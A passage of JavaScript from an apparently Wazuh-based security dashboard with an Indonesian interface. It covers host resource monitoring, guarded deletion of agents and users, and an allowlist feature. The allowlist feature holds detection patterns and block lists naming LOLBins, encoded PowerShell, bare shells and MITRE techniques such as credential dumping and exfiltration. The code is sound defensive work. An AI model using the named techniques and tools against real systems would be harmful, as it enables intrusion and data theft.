        <span class="mono text-[11px] text-slate-500">${Number((data.ports || []).length)} port · sumber=${escapeHtml(String(data.resident_unit_detected || "kb").toUpperCase())}</span>
      `;
    }
    renderSyscollectorProcBody();
  } catch (err) {
    activeSyscollectorData = { connected: false, detail: err.message };
    if (summaryEl) summaryEl.textContent = "Gagal mengambil rincian proses resource.";
    renderSyscollectorProcBody();
  }
}

function openSyscollectorProcModal(wazuhNumericId) {
  const numId = String(wazuhNumericId || "").trim();
  if (numId) openProcessInspectorModal({ mode: "syscollector", numId });
}

function openLocalManagerProcModal(hostLabel) {
  openProcessInspectorModal({ mode: "local", hostLabel: hostLabel || lastLocalBackendMeta?.host_name || "manager" });
}

function renderHeartbeatHosts(hosts, selectedHost) {
  const grid = document.getElementById("heartbeat-hosts-grid");
  const sel = document.getElementById("res-history-host");
  if (sel) {
    const curVal = sel.value;
    const mgrDefault = hosts.find(h => ["wazuh_manager", "ueba_backend"].includes(String(h.host_role || "").toLowerCase())) || hosts[0];
    sel.innerHTML = `<option value="">Otomatis (${escapeHtml(mgrDefault?.host_name || "-")})</option>` +
      hosts.map(h => {
        const srcTag = h.reported_by === "syscollector_5m" ? "Syscollector 5m" : (h.host_role || "host");
        return `<option value="${escapeHtml(h.host_name)}">${escapeHtml(h.host_name)} (${escapeHtml(srcTag)})</option>`;
      }).join("");
    if (curVal && hosts.some(h => h.host_name === curVal)) sel.value = curVal;
    else if (selectedHost) sel.value = selectedHost;
  }
  if (!grid) return;
  if (!hosts.length) {
    grid.innerHTML = `
      <div class="panel p-6 text-sm text-slate-500 md:col-span-2 xl:col-span-3 text-center">
        Belum ada laporan heartbeat eksternal (<span class="mono">POST /api/v1/system/host-metrics</span>). Klik <strong>Panduan Heartbeat (60 dtk)</strong> di kanan atas untuk mengaktifkan monitor pada VPS Wazuh / VM endpoint.
      </div>
    `;
    return;
  }

  const barRow = (label, pct, detail) => {
    const hasVal = pct !== null && pct !== undefined;
    const num = hasVal ? Number(pct) : 0;
    const barCls = !hasVal ? "bg-slate-200" : (num >= 85 ? "bg-red-500" : num >= 65 ? "bg-amber-500" : "bg-blue-500");
    return `
      <div class="space-y-1">
        <div class="flex items-center justify-between text-xs">
          <span class="text-slate-600 font-medium">${label}</span>
          <span class="mono text-slate-800">${hasVal ? `${num.toFixed(1)}%` : '<span class="text-slate-400">Tidak diukur</span>'} ${detail ? `<span class="text-slate-400">(${escapeHtml(detail)})</span>` : ""}</span>
        </div>
        <div class="h-1.5 w-full rounded-full bg-slate-100 overflow-hidden">
          <div class="h-full rounded-full ${barCls}" style="width: ${hasVal ? Math.min(100, Math.max(0, num)) : 0}%"></div>
        </div>
      </div>
    `;
  };

  grid.innerHTML = hosts.map(h => {
    const ageLabel = h.age_seconds !== null && h.age_seconds !== undefined ? `${h.age_seconds} dtk lalu` : "--";
    const matchedSys = lastSyscollectorAgents.find(a =>
      String(a.wazuh_numeric_id) === String(h.agent_id || "") ||
      String(a.agent_name || "").toLowerCase() === String(h.host_name || "").toLowerCase()
    );
    const isSysFallback = h.reported_by === "syscollector_5m";
    let statusBadge;
    if (isSysFallback) {
      const sysOnline = matchedSys ? Boolean(matchedSys.is_online) : false;
      statusBadge = sysOnline
        ? `<span class="sev border-blue-200 bg-blue-50 text-blue-700">SYSCOLLECTOR · ${ageLabel}</span>`
        : `<span class="sev border-slate-200 bg-slate-100 text-slate-500">OFF · ${ageLabel}</span>`;
    } else {
      statusBadge = h.is_stale
        ? `<span class="sev sev-warning">STALE (${ageLabel})</span>`
        : `<span class="sev sev-normal">ONLINE · ${ageLabel}</span>`;
    }
    const logsMeta = (h.archives_size_mb !== null && h.archives_size_mb !== undefined) || (h.alerts_size_mb !== null && h.alerts_size_mb !== undefined)
      ? `<div class="pt-3 border-t border-slate-100 flex flex-wrap justify-between gap-2 text-[11.5px] text-slate-500 mono">
           <span>archives.json: ${h.archives_size_mb ?? "-"} MB</span>
           <span>alerts.json: ${h.alerts_size_mb ?? "-"} MB</span>
         </div>`
      : "";
    const isLocalHost = ["wazuh_manager", "ueba_backend"].includes(String(h.host_role || "").toLowerCase()) ||
      (lastLocalBackendMeta?.host_name && String(h.host_name || "").toLowerCase() === String(lastLocalBackendMeta.host_name).toLowerCase());
    const actionLabel = isLocalHost
      ? "Lihat Proses Manager →"
      : (matchedSys ? "Lihat Proses Syscollector →" : "Cek Sumber Proses →");
    const subMeta = isSysFallback
      ? `endpoint Syscollector 5m${matchedSys?.os_family ? ` · ${escapeHtml(matchedSys.os_family)}` : ""}`
      : `${escapeHtml(h.host_role)} · uptime ${formatDurationSeconds(h.uptime_sec)}`;
    const isWinHost = String(h.os_family || matchedSys?.os_family || "").toLowerCase().includes("win");
    const swapLabel = isWinHost ? "Pagefile / Swap" : "Swap";
    const diskDrive = isWinHost ? String(h.extra?.disk_drive || "C:") : "/";
    const diskLabel = `Disk (${diskDrive})`;
    return `
      <div class="panel p-6 space-y-4 cursor-pointer hover:border-blue-300 hover:shadow-md transition-all" data-hb-host="${escapeHtml(h.host_name)}" data-hb-role="${escapeHtml(h.host_role || "")}" data-hb-agent="${escapeHtml(h.agent_id || "")}" title="Klik untuk melihat proses & penggunaan resource">
        <div class="flex items-start justify-between gap-3">
          <div>
            <div class="text-base font-bold text-slate-900 mono">${escapeHtml(h.host_name)}</div>
            <div class="text-xs text-slate-500">${subMeta}</div>
          </div>
          ${statusBadge}
        </div>
        <div class="space-y-3">
          ${barRow("CPU", h.cpu_percent, h.cpu_cores ? `${h.cpu_cores} core` : "")}
          ${barRow("RAM", h.ram_percent, h.ram_total_mb ? `${Math.round(h.ram_used_mb || 0)}/${Math.round(h.ram_total_mb)} MB` : "")}
          ${barRow(swapLabel, h.swap_percent, h.swap_total_mb ? `${Math.round(h.swap_used_mb || 0)}/${Math.round(h.swap_total_mb)} MB` : "")}
          ${barRow(diskLabel, h.disk_percent, h.disk_total_gb ? `${Number(h.disk_used_gb || 0).toFixed(1)}/${Number(h.disk_total_gb).toFixed(1)} GB` : "")}
        </div>
        ${logsMeta}
        <div class="pt-2 border-t border-slate-100 flex items-center justify-between text-xs font-semibold text-blue-700">
          <span>${isLocalHost ? "Sumber: Host VPS Real-Time" : (isSysFallback ? "Sumber: Snapshot Syscollector 5m" : "Sumber: Heartbeat 60s")}</span>
          <span>${actionLabel}</span>
        </div>
      </div>
    `;
  }).join("");
}

function renderResourceTrendChart(history, hostName) {
  const canvas = document.getElementById("resourceTrendChart");
  if (!canvas || typeof Chart === "undefined") return;
  const labels = history.map(r => formatCompactTime(r.reported_at) || r.reported_at || "");
  const cpuPts = history.map(r => r.cpu_percent);
  const ramPts = history.map(r => r.ram_percent);
  const diskPts = history.map(r => r.disk_percent);

  const hasCpu = cpuPts.some(v => v !== null && v !== undefined);
  const hasDisk = diskPts.some(v => v !== null && v !== undefined);
  const noteEl = document.getElementById("res-history-note");
  if (noteEl) {
    const isSysOnly = history.length > 0 && !hasCpu && !hasDisk;
    noteEl.textContent = isSysOnly
      ? `Endpoint '${hostName || "-"}' menggunakan snapshot Syscollector 5 menit (menampilkan RAM %). Pasang heartbeat 60s bila ingin melacak CPU % & Disk %.`
      : "Grafik CPU %, RAM %, dan Disk % berdasarkan snapshot heartbeat 60s maupun Syscollector endpoint 5m.";
  }

  const cpuLabel = hasCpu ? `CPU % (${hostName || "Host"})` : `CPU % (N/A · Syscollector 5m)`;
  const ramLabel = `RAM % (${hostName || "Host"})`;
  const diskLabel = hasDisk ? "Disk %" : "Disk % (N/A · Syscollector 5m)";

  if (resourceTrendChartInstance) {
    resourceTrendChartInstance.data.labels = labels;
    resourceTrendChartInstance.data.datasets[0].label = cpuLabel;
    resourceTrendChartInstance.data.datasets[0].data = cpuPts;
    resourceTrendChartInstance.data.datasets[1].label = ramLabel;
    resourceTrendChartInstance.data.datasets[1].data = ramPts;
    resourceTrendChartInstance.data.datasets[2].label = diskLabel;
    resourceTrendChartInstance.data.datasets[2].data = diskPts;
    resourceTrendChartInstance.update("none");
    return;
  }

  const ct = getChartTheme();
  resourceTrendChartInstance = new Chart(canvas.getContext("2d"), {
    type: "line",
    data: {
      labels,
      datasets: [
        { label: cpuLabel, data: cpuPts, spanGaps: true, borderColor: "#2563eb", backgroundColor: "rgba(37,99,235,0.08)", borderWidth: 2, tension: 0.25, pointRadius: 4, pointHoverRadius: 6 },
        { label: ramLabel, data: ramPts, spanGaps: true, borderColor: "#4f46e5", backgroundColor: "rgba(79,70,229,0.08)", borderWidth: 2, tension: 0.25, pointRadius: 4, pointHoverRadius: 6 },
        { label: diskLabel, data: diskPts, spanGaps: true, borderColor: "#10b981", backgroundColor: "rgba(16,185,129,0.06)", borderWidth: 2, tension: 0.25, pointRadius: 4, pointHoverRadius: 6 }
      ]
    },
    options: {
      responsive: true,
      maintainAspectRatio: false,
      animation: false,
      plugins: {
        legend: { labels: { color: ct.legendColor, font: { size: 12 } } },
        tooltip: {
          backgroundColor: ct.tooltipBg,
          borderColor: ct.tooltipBorder,
          borderWidth: 1,
          titleColor: ct.tooltipTitle,
          bodyColor: ct.tooltipBody
        }
      },
      scales: {
        x: { ticks: { color: ct.tickColor, font: { size: 11 } }, grid: { color: ct.gridMinor } },
        y: { min: 0, max: 100, ticks: { color: ct.tickColor, font: { size: 11 } }, grid: { color: ct.gridMajor } }
      }
    }
  });
}

function bindResourcesHandlers() {
  document.getElementById("btn-refresh-resources")?.addEventListener("click", () => loadSystemResources(false));
  document.getElementById("res-history-host")?.addEventListener("change", () => loadSystemResources(false));
  document.getElementById("btn-toggle-hb-guide")?.addEventListener("click", () => {
    document.getElementById("heartbeat-guide-card")?.classList.toggle("hidden");
  });

  document.getElementById("btn-open-local-proc")?.addEventListener("click", () => {
    openLocalManagerProcModal();
  });

  document.getElementById("tbody-syscollector")?.addEventListener("click", e => {
    const trigger = e.target.closest("[data-syscollector-id]");
    if (!trigger) return;
    const id = trigger.getAttribute("data-syscollector-id");
    if (id) openSyscollectorProcModal(id);
  });

  document.getElementById("heartbeat-hosts-grid")?.addEventListener("click", e => {
    const card = e.target.closest("[data-hb-host]");
    if (!card) return;
    const hostName = card.getAttribute("data-hb-host") || "";
    const hostRole = (card.getAttribute("data-hb-role") || "").toLowerCase();
    const hbAgentId = card.getAttribute("data-hb-agent") || "";

    const isLocalHost = ["wazuh_manager", "ueba_backend"].includes(hostRole) ||
      (lastLocalBackendMeta?.host_name && hostName.toLowerCase() === String(lastLocalBackendMeta.host_name).toLowerCase());
    if (isLocalHost) {
      openLocalManagerProcModal(hostName);
      return;
    }
    const matchedSys = lastSyscollectorAgents.find(a =>
      (hbAgentId && String(a.wazuh_numeric_id) === String(hbAgentId)) ||
      String(a.agent_name || "").toLowerCase() === hostName.toLowerCase()
    );
    if (matchedSys?.wazuh_numeric_id) {
      openSyscollectorProcModal(matchedSys.wazuh_numeric_id);
      return;
    }
    showToast(`Host '${hostName}' belum terhubung ke ID Syscollector (:55000). Buka baris endpoint pada tabel Layer 1B di atas untuk melihat daftar prosesnya.`, "info");
  });

  document.getElementById("btn-close-sysproc")?.addEventListener("click", closeSyscollectorProcModal);
  document.getElementById("btn-close-sysproc-x")?.addEventListener("click", closeSyscollectorProcModal);
  document.getElementById("modal-syscollector-proc")?.addEventListener("click", e => {
    if (e.target?.id === "modal-syscollector-proc") closeSyscollectorProcModal();
  });

  document.querySelectorAll(".sysproc-tab-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      setSyscollectorProcTab(btn.getAttribute("data-sysproc-tab") || "apps");
    });
  });

  document.getElementById("sysproc-sort")?.addEventListener("change", () => {
    if (activeProcInspectorTarget) openProcessInspectorModal(activeProcInspectorTarget);
  });
  document.getElementById("btn-refresh-sysproc")?.addEventListener("click", () => {
    if (activeProcInspectorTarget) openProcessInspectorModal(activeProcInspectorTarget);
  });
  document.getElementById("sysproc-search")?.addEventListener("input", renderSyscollectorProcBody);

  document.getElementById("sysproc-body")?.addEventListener("click", e => {
    const appRow = e.target.closest("[data-filter-app]");
    if (!appRow) return;
    const appName = appRow.getAttribute("data-filter-app") || "";
    const inp = document.getElementById("sysproc-search");
    if (inp) inp.value = appName;
    setSyscollectorProcTab("pids");
  });

  document.addEventListener("keydown", e => {
    if (e.key === "Escape" && activeSyscollectorAgentId) closeSyscollectorProcModal();
  });
}

// ============================================================================
// 11. SAFE AGENT DECOMMISSION / DELETE MODAL
// ============================================================================
let pendingDeleteAgentPreview = null;

function validateDeleteAgentFormState() {
  const execBtn = document.getElementById("btn-exec-delete-agent");
  const confirmInp = document.getElementById("del-agent-confirm-input");
  const forceChk = document.getElementById("del-agent-force-active");
  const purgeChk = document.getElementById("del-agent-purge-history");
  if (!execBtn || !pendingDeleteAgentPreview) return;

  const matchesName = (confirmInp?.value || "").trim() === pendingDeleteAgentPreview.agent_id;
  const forceOk = !pendingDeleteAgentPreview.is_online || Boolean(forceChk?.checked);
  const purgeOk = !pendingDeleteAgentPreview.has_forensic_history || Boolean(purgeChk?.checked);
  execBtn.disabled = !(matchesName && forceOk && purgeOk);
}

function closeDeleteAgentModal() {
  pendingDeleteAgentPreview = null;
  const modal = document.getElementById("modal-delete-agent");
  const confirmInp = document.getElementById("del-agent-confirm-input");
  if (confirmInp) confirmInp.value = "";
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

async function openDeleteAgentModal(agentId) {
  if (!isSuperAdmin()) {
    showToast("Penghapusan agent hanya diizinkan untuk peran super_admin.", "warn");
    return;
  }
  if (!agentId) return;
  try {
    const res = await apiFetch(`${API_BASE}/agents/${encodeURIComponent(agentId)}/delete-preview`);
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);

    if (data.is_protected) {
      showToast(`Agent '${agentId}' diproteksi sistem dan tidak boleh dihapus.`, "warn");
      return;
    }
    if (data.read_only_locked) {
      showToast("Terkunci (Read-Only): Penghapusan agent dinonaktifkan saat APP_ENV=public (kecuali ALLOW_PUBLIC_SETTINGS_EDIT=true).", "warn");
      return;
    }

    pendingDeleteAgentPreview = data;
    document.getElementById("del-agent-subtitle").textContent = `${data.agent_id} · ${String(data.os_type || "").toUpperCase()} · ${data.is_online ? "ON (Active)" : "OFF"}`;
    document.getElementById("del-agent-target-label").textContent = data.agent_id;
    document.getElementById("del-agent-confirm-input").value = "";

    const metaBox = document.getElementById("del-agent-impact-meta");
    if (metaBox) {
      metaBox.innerHTML = `
        <div><strong>Target VM:</strong> <span class="mono text-slate-900">${escapeHtml(data.agent_id)}</span> (${data.is_online ? '<span class="text-emerald-700 font-semibold">ON · Active</span>' : '<span class="text-slate-600 font-semibold">OFF</span>'})</div>
        <div><strong>Data Terkait:</strong> ${Number(data.users_count || 0)} profil pengguna · ${Number(data.evaluations_count || 0)} evaluasi · ${Number(data.alerts_count || 0)} alert forensik</div>
      `;
    }

    const forceWrap = document.getElementById("del-agent-force-wrap");
    const forceChk = document.getElementById("del-agent-force-active");
    if (forceChk) forceChk.checked = false;
    if (forceWrap) forceWrap.classList.toggle("hidden", !data.is_online);

    const purgeWrap = document.getElementById("del-agent-purge-wrap");
    const purgeChk = document.getElementById("del-agent-purge-history");
    const purgeDesc = document.getElementById("del-agent-purge-desc");
    if (purgeChk) purgeChk.checked = false;
    if (purgeWrap) purgeWrap.classList.toggle("hidden", !data.has_forensic_history);
    if (purgeDesc && data.has_forensic_history) {
      purgeDesc.textContent = `Agent ini memiliki ${data.evaluations_count} evaluasi perilaku dan ${data.alerts_count} alert forensik di SQLite. Untuk menjaga keutuhan audit trail, Anda wajib memberi konfirmasi eksplisit bila ingin menghapus seluruh riwayatnya.`;
    }

    const wazuhChk = document.getElementById("del-agent-remove-wazuh");
    if (wazuhChk) wazuhChk.checked = true;

    validateDeleteAgentFormState();
    const modal = document.getElementById("modal-delete-agent");
    if (modal) {
      modal.classList.remove("hidden");
      modal.classList.add("flex");
    }
  } catch (err) {
    showToast(`Gagal memeriksa data agent: ${err.message}`, "error");
  }
}

function bindDeleteAgentModalHandlers() {
  document.getElementById("btn-cancel-del-agent")?.addEventListener("click", closeDeleteAgentModal);
  document.getElementById("btn-cancel-del-agent-x")?.addEventListener("click", closeDeleteAgentModal);
  document.getElementById("del-agent-confirm-input")?.addEventListener("input", validateDeleteAgentFormState);
  document.getElementById("del-agent-force-active")?.addEventListener("change", validateDeleteAgentFormState);
  document.getElementById("del-agent-purge-history")?.addEventListener("change", validateDeleteAgentFormState);

  document.getElementById("form-delete-agent")?.addEventListener("submit", async e => {
    e.preventDefault();
    if (!pendingDeleteAgentPreview) return;
    const aid = pendingDeleteAgentPreview.agent_id;
    const btn = document.getElementById("btn-exec-delete-agent");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Menghapus...";
    }
    try {
      const payload = {
        confirm_agent_id: (document.getElementById("del-agent-confirm-input")?.value || "").trim(),
        force_active: Boolean(document.getElementById("del-agent-force-active")?.checked),
        purge_history: Boolean(document.getElementById("del-agent-purge-history")?.checked),
        remove_from_wazuh: Boolean(document.getElementById("del-agent-remove-wazuh")?.checked)
      };
      const res = await apiFetch(`${API_BASE}/agents/${encodeURIComponent(aid)}/delete`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);

      closeDeleteAgentModal();
      closeFleetAgentDetail();
      showToast(data.message || `Agent '${aid}' dihapus.`, "success");
      await Promise.all([fetchAgentFleet(true, { silent: true }), refreshAll()]);
    } catch (err) {
      showToast(`Penghapusan agent dibatalkan: ${err.message}`, "error");
      validateDeleteAgentFormState();
    } finally {
      if (btn) btn.textContent = "Hapus Permanen Agent";
    }
  });

  bindDeleteAgentUserModalHandlers();
}

// ============================================================================
// 12. SAFE ENTITY / USER DELETION MODAL
// ============================================================================
let pendingDeleteUserPreview = null;

function validateDeleteAgentUserFormState() {
  const execBtn = document.getElementById("btn-exec-delete-user");
  const confirmInp = document.getElementById("del-user-confirm-input");
  const purgeChk = document.getElementById("del-user-purge-history");
  if (!execBtn || !pendingDeleteUserPreview) return;

  const matchesName = (confirmInp?.value || "").trim().toLowerCase() === String(pendingDeleteUserPreview.user_id || "").toLowerCase();
  const purgeOk = !pendingDeleteUserPreview.has_forensic_history || Boolean(purgeChk?.checked);
  execBtn.disabled = !(matchesName && purgeOk);
}

function closeDeleteAgentUserModal() {
  pendingDeleteUserPreview = null;
  const modal = document.getElementById("modal-delete-agent-user");
  const confirmInp = document.getElementById("del-user-confirm-input");
  if (confirmInp) confirmInp.value = "";
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

async function openDeleteAgentUserModal(agentId, userId) {
  if (!isSuperAdmin()) {
    showToast("Penghapusan entitas user hanya diizinkan untuk peran super_admin.", "warn");
    return;
  }
  if (!agentId || !userId) return;
  try {
    const res = await apiFetch(`${API_BASE}/agents/${encodeURIComponent(agentId)}/users/${encodeURIComponent(userId)}/delete-preview`);
    const data = await res.json();
    if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);

    if (data.is_protected) {
      showToast(`Entitas '${userId}' diproteksi sistem dan tidak boleh dihapus.`, "warn");
      return;
    }
    if (data.read_only_locked) {
      showToast("Terkunci (Read-Only): Penghapusan entitas dinonaktifkan saat APP_ENV=public.", "warn");
      return;
    }

    pendingDeleteUserPreview = data;
    const typeLabel = data.is_security_bucket ? "Auth Security Bucket" : `Akun ${data.profile_baseline || "User"}`;
    document.getElementById("del-user-subtitle").textContent = `${data.agent_id} / ${data.user_id} · ${typeLabel}`;
    document.getElementById("del-user-target-label").textContent = data.user_id;
    document.getElementById("del-user-confirm-input").value = "";

    const metaBox = document.getElementById("del-user-impact-meta");
    if (metaBox) {
      metaBox.innerHTML = `
        <div><strong>Target Entitas:</strong> <span class="mono text-slate-900">${escapeHtml(data.agent_id)} / ${escapeHtml(data.user_id)}</span></div>
        <div><strong>Tipe &amp; Baseline:</strong> ${escapeHtml(typeLabel)} · ${data.is_security_bucket ? "Tidak dihitung ke MATURE host" : `${Number(data.clean_window_count || 0)}/50 clean windows (${escapeHtml(data.baseline_status)})`}</div>
        <div><strong>Data Terkait:</strong> ${Number(data.evaluations_count || 0)} evaluasi · ${Number(data.alerts_count || 0)} alert forensik</div>
      `;
    }

    const baseWarn = document.getElementById("del-user-baseline-warn");
    if (baseWarn) baseWarn.classList.toggle("hidden", Boolean(data.is_security_bucket) || Number(data.clean_window_count || 0) === 0);

    const purgeWrap = document.getElementById("del-user-purge-wrap");
    const purgeChk = document.getElementById("del-user-purge-history");
    const purgeDesc = document.getElementById("del-user-purge-desc");
    if (purgeChk) purgeChk.checked = false;
    if (purgeWrap) purgeWrap.classList.toggle("hidden", !data.has_forensic_history);
    if (purgeDesc && data.has_forensic_history) {
      purgeDesc.textContent = `Entitas ini memiliki ${data.evaluations_count} evaluasi perilaku dan ${data.alerts_count} alert forensik di SQLite. Konfirmasi eksplisit diperlukan untuk membersihkan riwayatnya.`;
    }

    validateDeleteAgentUserFormState();
    const modal = document.getElementById("modal-delete-agent-user");
    if (modal) {
      modal.classList.remove("hidden");
      modal.classList.add("flex");
    }
  } catch (err) {
    showToast(`Gagal memeriksa data entitas user: ${err.message}`, "error");
  }
}

function bindDeleteAgentUserModalHandlers() {
  document.getElementById("btn-cancel-del-user")?.addEventListener("click", closeDeleteAgentUserModal);
  document.getElementById("btn-cancel-del-user-x")?.addEventListener("click", closeDeleteAgentUserModal);
  document.getElementById("del-user-confirm-input")?.addEventListener("input", validateDeleteAgentUserFormState);
  document.getElementById("del-user-purge-history")?.addEventListener("change", validateDeleteAgentUserFormState);

  document.getElementById("form-delete-agent-user")?.addEventListener("submit", async e => {
    e.preventDefault();
    if (!pendingDeleteUserPreview) return;
    const aid = pendingDeleteUserPreview.agent_id;
    const uid = pendingDeleteUserPreview.user_id;
    const btn = document.getElementById("btn-exec-delete-user");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Menghapus...";
    }
    try {
      const payload = {
        confirm_user_id: (document.getElementById("del-user-confirm-input")?.value || "").trim(),
        purge_history: Boolean(document.getElementById("del-user-purge-history")?.checked)
      };
      const res = await apiFetch(`${API_BASE}/agents/${encodeURIComponent(aid)}/users/${encodeURIComponent(uid)}/delete`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);

      if (selectedDeepDiveUser && selectedDeepDiveUser.agent_id === aid && selectedDeepDiveUser.user_id === uid) {
        selectedDeepDiveUser = null;
      }
      closeDeleteAgentUserModal();
      showToast(data.message || `Entitas '${uid}' dihapus dari '${aid}'.`, "success");
      await Promise.all([
        fetchAgentFleet(false, { silent: true }),
        selectFleetAgent(aid),
        refreshAll(),
      ]);
    } catch (err) {
      showToast(`Penghapusan entitas user dibatalkan: ${err.message}`, "error");
      validateDeleteAgentUserFormState();
    } finally {
      if (btn) btn.textContent = "Hapus Entitas";
    }
  });
}


// ============================================================================
// 11. TAHAP 4B: APPROVE & LEARN UI, SCOPED ALLOWLIST, DRIFT & COLAB EXPORT
// ============================================================================
const AL_NON_BYPASSABLE_MITRE = new Set([
  "T1003", "T1003.008", "T1110", "T1059.001", "T1027",
  "T1548", "T1548.003", "T1053", "T1053.003", "T1053.005",
  "T1098", "T1098.004", "T1543.003", "T1547.001",
  "T1083", "T1560", "T1560.001", "T1041", "T1105",
  "T1566.001", "T1204.002", "T1574.001", "T1052.001",
]);
const AL_BARE_SHELLS = new Set([
  "cmd.exe", "cmd", "powershell.exe", "powershell", "pwsh.exe", "pwsh",
  "bash", "sh", "zsh", "/bin/sh", "/bin/bash",
]);
const AL_BROAD_PATHS = new Set(["c:\\", "c:/", "c:", "/", "\\", "."]);

let cachedAllowlistRules = [];
let pendingRollbackRule = null;
let pendingReprofileTarget = null;
let exportMlManifestTimer = null;

function _hasWildcardClient(val) {
  const txt = String(val || "").trim().toLowerCase();
  return txt.includes("*") || txt.includes("?") || txt.includes(".+");
}

function _derivePathPrefixClient(rawTarget) {
  const txt = String(rawTarget || "").trim();
  if (!txt || AL_BROAD_PATHS.has(txt.toLowerCase())) return "";
  if (/^\d{1,3}(?:\.\d{1,3}){3}$/.test(txt)) return "";
  const sep = txt.includes("\\") ? "\\" : (txt.includes("/") ? "/" : "");
  if (!sep) return "";
  const idx = txt.lastIndexOf(sep);
  if (idx <= 0) return "";
  const lastSeg = txt.slice(idx + 1);
  if (lastSeg.includes(".")) {
    const dirPart = txt.slice(0, idx + 1);
    return AL_BROAD_PATHS.has(dirPart.toLowerCase()) ? "" : dirPart;
  }
  return txt;
}

function detectHardMitreClient(item) {
  const reasons = [];
  const mitre = Array.isArray(item?.mitre_techniques) ? item.mitre_techniques : [];
  mitre.forEach(m => {
    const tid = String(m?.technique_id || "").trim().toUpperCase();
    const base = tid.split(".")[0];
    if (tid && (AL_NON_BYPASSABLE_MITRE.has(tid) || AL_NON_BYPASSABLE_MITRE.has(base))) {
      reasons.push(`MITRE ${tid}`);
    }
  });
  const fe = item?.forensic_evidence || {};
  const feats = item?.features || {};
  const failedVal = Number(feats.failed_logon_count ?? feats.failed_auth_count ?? feats.failed_count ?? 0);
  if (failedVal >= 3) reasons.push(`BruteForce(${failedVal})`);
  if (Number(feats.object_access_denied_count ?? feats.sensitive_file_access_count ?? 0) >= 1) reasons.push("SensitiveAccess");
  if (Number(feats.persistence_or_account_mod_count ?? 0) >= 1) reasons.push("PersistenceMod");
  if (Number(feats.encoded_or_lolbin_count ?? feats.exec_from_temp_or_obfuscated_count ?? 0) >= 1) reasons.push("LOLBin/TempExec");

  const critRules = new Set(["5404", "5405", "5551", "5712", "5763", "60109", "92032", "92039", "92041"]);
  (fe.triggered_wazuh_rules || []).forEach(r => {
    const rs = String(r || "").trim();
    if (critRules.has(rs) || (rs === "60122" && failedVal >= 3)) reasons.push(`Rule ${rs}`);
  });

  const cmds = (fe.sample_command_lines || []).map(c => String(c || ""));
  const procs = (fe.observed_processes || []).map(p => String(p || "").toLowerCase());
  const lolbins = ["certutil", "mshta", "bitsadmin", "regsvr32"];
  lolbins.forEach(lol => {
    if (procs.some(p => p === lol || p === `${lol}.exe`) || cmds.some(c => new RegExp(`(?:^|[\\s"'\\\\/])${lol}(?:\\.exe)?(?:\\s|$)`, "i").test(c))) {
      reasons.push(`LOLBin(${lol})`);
    }
  });
  if (cmds.some(c => /(?:^|\s)-(?:enc|encodedcommand)(?:\s|$)/i.test(c))) {
    reasons.push("EncodedPowerShell");
  }
  const uniq = [...new Set(reasons)];
  return { blocked: uniq.length > 0, reasons: uniq };
}

function syncApproveLearnFlyoutState(item) {
  const wrap = document.getElementById("approve-learn-wrap");
  const chk = document.getElementById("al-enable-chk");
  const panel = document.getElementById("al-config-panel");
  const banner = document.getElementById("al-hard-mitre-banner");
  const reasonEl = document.getElementById("al-hard-mitre-reason");
  const procInp = document.getElementById("al-crit-process");
  const tgtInp = document.getElementById("al-crit-target");
  const cmdInp = document.getElementById("al-crit-cmd");
  const parentInp = document.getElementById("al-crit-parent");
  const scopeSel = document.getElementById("al-rule-scope");
  const ttlSel = document.getElementById("al-ttl-days");
  const tcChk = document.getElementById("al-bind-time-ctx");
  const relWrap = document.getElementById("al-release-quarantine-wrap");
  const relChk = document.getElementById("al-release-quarantine");
  const relNote = document.getElementById("al-release-quarantine-note");
  if (!wrap || !chk || !panel) return;

  chk.checked = false;
  if (tcChk) tcChk.checked = false;
  if (relChk) relChk.checked = false;
  if (scopeSel) scopeSel.value = "entity_only";
  if (ttlSel) ttlSel.value = "30";

  const fe = item?.forensic_evidence || {};
  let defProc = (fe.observed_processes || [])[0] || "";
  if (!defProc && (fe.sample_command_lines || [])[0]) {
    const raw = String(fe.sample_command_lines[0]).trim();
    const head = raw.startsWith('"') && raw.indexOf('"', 1) > 1 ? raw.slice(1, raw.indexOf('"', 1)) : raw.split(/\s+/)[0];
    defProc = head.replace(/\\/g, "/").split("/").pop().toLowerCase();
  }
  const defTarget = (fe.observed_targets || []).map(_derivePathPrefixClient).find(Boolean) || "";
  let defParent = "";
  const firstPair = String((fe.parent_child_pairs || [])[0] || "");
  if (firstPair.includes("->")) {
    defParent = firstPair.split("->")[0].trim();
  }

  if (procInp) procInp.value = defProc;
  if (tgtInp) tgtInp.value = defTarget;
  if (cmdInp) cmdInp.value = "";
  if (parentInp) parentInp.value = defParent;

  const hardGuard = detectHardMitreClient(item);
  chk.disabled = hardGuard.blocked;
  if (banner) {
    banner.classList.toggle("hidden", !hardGuard.blocked);
    if (reasonEl && hardGuard.blocked) {
      reasonEl.textContent = `Event mengandung indikator MITRE kritikal (${hardGuard.reasons.join(", ")}) dan tidak dapat dimasukkan ke Allowlist demi mencegah Baseline Poisoning.`;
    }
  }

  const isProfiling = String(item?.baseline_state_at_eval || "").toUpperCase() === "PROFILING";
  const showRel = Boolean(isProfiling && item?.is_quarantined);
  if (relWrap && relChk) {
    relWrap.classList.toggle("hidden", !showRel);
    const winEndMs = Date.parse(String(item?.window_end || ""));
    const isWindowClosed = Number.isFinite(winEndMs) && winEndMs <= Date.now();
    const canRel = showRel && !hardGuard.blocked && isWindowClosed;
    relChk.disabled = !canRel;
    if (!canRel) relChk.checked = false;
    if (relNote) relNote.classList.toggle("hidden", !showRel || isWindowClosed);
    relWrap.title = isWindowClosed ? "" : "Tersedia setelah jendela jam ini selesai.";
  }

  applyRoleBasedUiAccess();
  updateApproveLearnPanelState();
}

function updateApproveLearnPanelState() {
  const wrap = document.getElementById("approve-learn-wrap");
  const statusSel = document.getElementById("triage-status");
  const chk = document.getElementById("al-enable-chk");
  const panel = document.getElementById("al-config-panel");
